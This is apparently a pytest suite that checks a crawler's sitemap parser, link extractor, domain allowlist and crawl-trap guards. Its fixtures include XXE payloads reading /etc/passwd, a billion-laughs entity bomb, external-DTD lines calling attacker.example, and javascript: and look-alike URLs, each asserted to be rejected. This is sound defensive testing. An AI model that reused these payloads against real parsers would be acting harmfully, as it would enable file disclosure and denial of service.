"""Sitemap XML hardening, HTML link discovery, crawl scope and trap guards."""

import pytest

from app.modules.crawling.links import extract_links, is_html
from app.modules.crawling.scope import (
    CrawlScope,
    QueryVariantGuard,
    ScopeRejected,
    is_subdomain_of,
    normalize_host,
    trap_reason,
    url_hash,
)
from app.modules.crawling.sitemaps import SitemapError, SitemapKind, parse_sitemap
from app.modules.knowledge.url_validation import UrlRejectedError

NS = 'xmlns="http://www.sitemaps.org/schemas/sitemap/0.9"'


def urlset(*locs: str) -> bytes:
    body = "".join(f"<url><loc>{loc}</loc></url>" for loc in locs)
    return f'<?xml version="1.0" encoding="UTF-8"?><urlset {NS}>{body}</urlset>'.encode()


# --- Sitemaps -------------------------------------------------------------------------------------------


def test_urlset() -> None:
    sitemap = parse_sitemap(urlset("https://example.com/a", "https://example.com/b"))
    assert sitemap.kind is SitemapKind.URLSET
    assert sitemap.locations == ["https://example.com/a", "https://example.com/b"]


def test_sitemap_index() -> None:
    data = f"<sitemapindex {NS}><sitemap><loc>https://example.com/s1.xml</loc></sitemap></sitemapindex>"
    sitemap = parse_sitemap(data.encode())
    assert sitemap.kind is SitemapKind.INDEX and sitemap.locations == ["https://example.com/s1.xml"]


def test_no_namespace_is_accepted_and_foreign_namespace_loc_ignored() -> None:
    data = (
        '<urlset xmlns:img="http://www.google.com/schemas/sitemap-image/1.1">'
        "<url><loc>https://example.com/a</loc><img:image><img:loc>https://cdn.evil.com/x.png</img:loc>"
        "</img:image></url></urlset>"
    )
    assert parse_sitemap(data.encode()).locations == ["https://example.com/a"]


XXE = b"""<?xml version="1.0"?>
<!DOCTYPE urlset [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<urlset xmlns="http://www.sitemaps.org/schemas/sitemap/0.9"><url><loc>&xxe;</loc></url></urlset>"""

BILLION_LAUGHS = b"""<?xml version="1.0"?>
<!DOCTYPE lolz [<!ENTITY lol "lol"><!ENTITY lol2 "&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;">
<!ENTITY lol3 "&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;">]>
<urlset><url><loc>&lol3;</loc></url></urlset>"""

EXTERNAL_DTD = b"""<?xml version="1.0"?>
<!DOCTYPE urlset SYSTEM "http://attacker.example/evil.dtd">
<urlset><url><loc>https://example.com/</loc></url></urlset>"""

PARAMETER_ENTITY = b"""<?xml version="1.0"?>
<!DOCTYPE urlset [<!ENTITY % remote SYSTEM "http://attacker.example/x.dtd"> %remote;]>
<urlset/>"""


@pytest.mark.parametrize("data", [XXE, BILLION_LAUGHS, EXTERNAL_DTD, PARAMETER_ENTITY])
def test_doctype_and_entities_are_rejected(data: bytes) -> None:
    with pytest.raises(SitemapError) as caught:
        parse_sitemap(data)
    assert caught.value.code == "doctype_not_allowed"


@pytest.mark.parametrize(
    ("data", "code"),
    [
        (b"<html><body>not a sitemap</body></html>", "not_a_sitemap"),
        (b"<urlset><url><loc>x</loc>", "malformed_xml"),
        (b"", "malformed_xml"),
        (b"\x1f\x8b\x08binary", "malformed_xml"),
    ],
)
def test_invalid_documents(data: bytes, code: str) -> None:
    with pytest.raises(SitemapError) as caught:
        parse_sitemap(data)
    assert caught.value.code == code


def test_entry_limit_truncates() -> None:
    sitemap = parse_sitemap(urlset(*[f"https://example.com/{i}" for i in range(20)]), max_entries=5)
    assert len(sitemap.locations) == 5 and sitemap.truncated


def test_overlong_loc_is_rejected() -> None:
    with pytest.raises(SitemapError):
        parse_sitemap(urlset("https://example.com/" + "a" * 5000))


def test_sitemap_does_not_validate_urls_itself() -> None:
    # Parsing only extracts strings; scope checks happen in the worker (see integration tests).
    data = urlset("javascript:alert(1)", "http://127.0.0.1/", "https://evil.com/")
    assert len(parse_sitemap(data).locations) == 3


# --- Links ---------------------------------------------------------------------------------------------


HTML = b"""<html><head><title>  Hello
  World </title><base href="/sub/"><link rel="canonical" href="https://example.com/canon">
<meta name="robots" content="index, follow"></head><body>
<a href="/a">A</a><a href="b#frag">B</a><a href="https://evil.com/">E</a>
<a href="javascript:alert(1)">J</a><a href="mailto:x@example.com">M</a>
<a rel="nofollow ugc" href="/skip">S</a><area href="/map"><a>no href</a>
<script>document.write('<a href="/scripted">')</script>
</body></html>"""


def test_extracts_links_and_metadata() -> None:
    page = extract_links(HTML, "text/html; charset=utf-8")
    assert page.title == "Hello World"
    assert page.base == "/sub/" and page.canonical == "https://example.com/canon"
    assert page.links == [
        "/a",
        "b#frag",
        "https://evil.com/",
        "javascript:alert(1)",
        "mailto:x@example.com",
        "/map",
    ]
    assert not page.nofollow and not page.noindex


def test_meta_robots_nofollow() -> None:
    page = extract_links(b'<meta name="robots" content="NOINDEX, NOFOLLOW"><a href="/a">', None)
    assert page.nofollow and page.noindex


def test_link_cap() -> None:
    html = "".join(f'<a href="/{i}">' for i in range(50)).encode()
    page = extract_links(html, "text/html", max_links=10)
    assert len(page.links) == 10 and page.truncated


def test_unknown_charset_falls_back() -> None:
    assert extract_links(b'<a href="/x">', "text/html; charset=not-a-charset").links == ["/x"]


@pytest.mark.parametrize(
    ("value", "expected"),
    [
        ("text/html", True),
        ("TEXT/HTML; charset=x", True),
        ("application/xhtml+xml", True),
        ("application/pdf", False),
    ],
)
def test_is_html(value: str, expected: bool) -> None:
    assert is_html(value) is expected


# --- Domain allowlist --------------------------------------------------------------------------------


SCOPE = CrawlScope(allowed_hosts=frozenset({"example.com", "docs.example.com"}))


@pytest.mark.parametrize(
    "url",
    [
        "https://evil-example.com/",
        "https://example.com.attacker.com/",
        "https://attacker-example.com/",
        "https://www.example.com/",  # subdomain not approved
        "https://sub.docs.example.com/",
        "https://examplecom/",
        "https://example.co/",
        "https://xn--exmple-cua.com/",  # IDN look-alike (exämple.com)
        "https://exämple.com/",
    ],
)
def test_hosts_outside_allowlist_are_rejected(url: str) -> None:
    with pytest.raises(ScopeRejected):
        SCOPE.check(url)


@pytest.mark.parametrize(
    ("url", "expected"),
    [
        ("https://EXAMPLE.com/a/../b#frag", "https://example.com/b"),
        ("https://example.com./x", "https://example.com/x"),
        ("https://docs.example.com/p?utm_source=x&b=2&a=1", "https://docs.example.com/p?a=1&b=2"),
    ],
)
def test_allowed_urls_are_normalised(url: str, expected: str) -> None:
    assert SCOPE.check(url) == expected


@pytest.mark.parametrize(
    ("href", "reason"),
    [
        ("javascript:alert(1)", "unsupported_scheme"),
        (" JavaScript:alert(1)", "unsupported_scheme"),
        ("java\nscript:alert(1)", "unsupported_scheme"),
        ("data:text/html,x", "unsupported_scheme"),
        ("mailto:a@example.com", "unsupported_scheme"),
        ("file:///etc/passwd", "unsupported_scheme"),
        ("tel:123", "unsupported_scheme"),
        ("ftp://example.com/x", "unsupported_scheme"),
        ("", "empty"),
        ("http://127.0.0.1/", "invalid_url"),
        ("https://example.com/?api_key=1", "invalid_url"),
        ("https://example.com:8443/", "invalid_url"),
        ("//evil.com/x", "domain_not_allowed"),
    ],
)
def test_rejections(href: str, reason: str) -> None:
    with pytest.raises(ScopeRejected) as caught:
        SCOPE.check(href, base="https://example.com/dir/page")
    assert caught.value.reason == reason


def test_relative_links_resolve_against_base() -> None:
    assert SCOPE.check("../up?x=1#f", base="https://example.com/a/b/c") == "https://example.com/a/up?x=1"
    assert SCOPE.check("//docs.example.com/z", base="https://example.com/") == "https://docs.example.com/z"


def test_include_and_exclude_globs() -> None:
    scope = CrawlScope(
        frozenset({"example.com"}), include_patterns=("/blog/*",), exclude_patterns=("*/draft*",)
    )
    assert scope.check("https://example.com/blog/post") == "https://example.com/blog/post"
    with pytest.raises(ScopeRejected, match="not_included"):
        scope.check("https://example.com/shop")
    with pytest.raises(ScopeRejected, match="excluded"):
        scope.check("https://example.com/blog/drafts/1")


def test_normalize_host() -> None:
    assert normalize_host("Example.COM.") == "example.com"
    assert normalize_host("bücher.example") == "xn--bcher-kva.example"
    for bad in [
        "https://example.com",
        "example.com/path",
        "*.example.com",
        "127.0.0.1",
        "localhost",
        "a b.com",
        "",
    ]:
        with pytest.raises(UrlRejectedError):
            normalize_host(bad)


def test_subdomain_boundaries() -> None:
    assert is_subdomain_of("www.example.com", "example.com")
    assert is_subdomain_of("a.b.example.com", "example.com")
    assert not is_subdomain_of("example.com", "example.com")
    assert not is_subdomain_of("evil-example.com", "example.com")
    assert not is_subdomain_of("example.com.attacker.com", "example.com")
    assert not is_subdomain_of("wwwexample.com", "example.com")


# --- Traps -----------------------------------------------------------------------------------------------


def test_trap_heuristics() -> None:
    assert trap_reason("https://example.com/" + "/".join(f"s{i}" for i in range(25))) == "path_too_deep"
    assert trap_reason("https://example.com/a/b/a/b/a/b/a/b") == "repeating_path"
    assert (
        trap_reason("https://example.com/?" + "&".join(f"p{i}=1" for i in range(11)))
        == "too_many_query_params"
    )
    assert trap_reason("https://example.com/calendar/2026/12") is None


def test_query_variant_guard() -> None:
    guard = QueryVariantGuard(limit=3)
    assert all(guard.allow(f"https://example.com/cal?month={m}") for m in range(3))
    assert not guard.allow("https://example.com/cal?month=99")
    assert guard.allow("https://example.com/cal")  # no query: unaffected
    assert guard.allow("https://example.com/other?page=1")


def test_url_hash_is_stable_sha256() -> None:
    assert url_hash("https://example.com/") == url_hash("https://example.com/")
    assert len(url_hash("x")) == 64
